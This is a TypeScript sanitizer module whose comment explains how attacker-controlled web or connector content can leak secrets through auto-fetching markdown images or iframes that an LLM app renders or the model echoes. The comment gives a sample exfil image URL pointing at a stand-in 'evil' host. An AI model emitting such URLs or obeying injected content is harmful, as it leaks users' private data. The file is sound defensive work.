/**
 * Inbound markdown-exfil sanitization (Phase 5, Inc 5.2).
 *
 * # The exfil channel this closes
 *
 * External content we ingest (web-search results, scraped pages,
 * connector outputs) is attacker-influenceable. If such content
 * contains an AUTO-FETCHING construct — a markdown image
 * `![](https://evil/?leak=<secret>)` or a raw `<img>` / `<iframe>` —
 * then when it is RENDERED (in a source card, the source pane, or
 * because the model echoed it into its reply) the browser fetches that
 * URL with no user action, exfiltrating whatever the attacker encoded
 * in the query string. This is the second leg of the "lethal trifecta"
 * (private data + untrusted content + egress channel).
 *
 * `wrapUntrustedContent` defends the LLM from treating ingested text as
 * instructions, but does NOT neutralize these render-time fetches.
 *
 * # What this does
 *
 * Rewrites every auto-fetching construct to inert text, BEFORE the
 * content is persisted / rendered / handed to the model:
 *
 *   - markdown inline image `![alt](url)`        → `[image omitted: alt]`
 *   - markdown reference image `![alt][ref]`     → `[image omitted: alt]`
 *   - raw HTML `<img …>`                         → `[image omitted]`
 *   - raw HTML `<iframe …>…</iframe>` (+ self-closing) → `[embedded frame omitted]`
 *
 * Ordinary links `[text](url)` are LEFT INTACT — a link is click-
 * initiated (the browser does not fetch `<a href>` on render), so it is
 * not an auto-exfil vector, and stripping links would gut legitimate
 * cited content. The invariant we guarantee: after this runs, no
 * image/iframe construct remains, so nothing auto-fetches on render.
 *
 * Robustness — the precise regexes above produce nice `[image omitted: …]`
 * placeholders for well-formed images, but CommonMark allows balanced
 * `[brackets]` and `\]`-escapes inside an image's alt text
 * (`![a [b]](url)`, `![a\]b](url)`) that a non-balancing regex cannot
 * match. So a FINAL BACKSTOP neutralizes the image MARKER itself — every
 * surviving `![` has its `!` dropped, degrading any missed image to an
 * ordinary (click-only) LINK, which never auto-fetches on render. This
 * makes the stated invariant hold regardless of bracket nesting/escaping:
 * after this runs no markdown image can form. (Links in untrusted content
 * are intentionally preserved — clicks are user-initiated — so degrading a
 * missed image to a link is consistent with that posture.)
 *
 * Idempotent: the placeholders contain no `![`, and the backstop leaves no
 * `![` behind, so applying this twice is a no-op on the second pass (call
 * sites layer it freely — e.g. at source-mint AND inside `wrapUntrustedContent`).
 *
 * Implementation note: a targeted regex transform on the markdown
 * source is deliberately chosen over a full remark/rehype AST parse —
 * the auto-fetch surface is small and well-defined, and a regex keeps
 * this a pure, dependency-free, synchronously-testable policy layer
 * (same posture as the egress SSRF guard). The worst case on a
 * pathological input is slightly garbled text, never a surviving
 * auto-fetch.
 */

function imagePlaceholder(alt: string): string {
  const a = alt.trim();
  return a.length > 0 ? `[image omitted: ${a}]` : "[image omitted]";
}

export function neutralizeMarkdownExfil(input: string): string {
  if (!input) return input;
  let out = input;

  // 1. Markdown inline image: ![alt](url "title") — the leading `!`
  //    distinguishes it from a link. alt may be empty.
  out = out.replace(/!\[([^\]]*)\]\([^)]*\)/g, (_m, alt: string) => imagePlaceholder(alt));

  // 2. Markdown reference-style image: ![alt][ref]
  out = out.replace(/!\[([^\]]*)\]\[[^\]]*\]/g, (_m, alt: string) => imagePlaceholder(alt));

  // 3. Raw HTML <img …> (self-closing or not).
  out = out.replace(/<img\b[^>]*>/gi, "[image omitted]");

  // 4. Raw HTML <iframe …>…</iframe>, then any stray/self-closing iframe tag.
  out = out.replace(/<iframe\b[^>]*>[\s\S]*?<\/iframe>/gi, "[embedded frame omitted]");
  out = out.replace(/<iframe\b[^>]*\/?>/gi, "[embedded frame omitted]");

  // 5. Backstop — neutralize the image MARKER for any image the precise
  //    passes above could not match (nested/escaped brackets in alt text).
  //    Dropping the `!` degrades `![…](…)` / `![…][ref]` to a click-only
  //    link, which never auto-fetches. Guarantees no markdown image can
  //    form, regardless of bracket nesting. Only matches `!` immediately
  //    followed by `[` (the image marker), so legitimate "Done! [link]"
  //    (with a space) is untouched, and the placeholders above (no `![`)
  //    are unaffected.
  out = out.replace(/!\[/g, "[");

  return out;
}
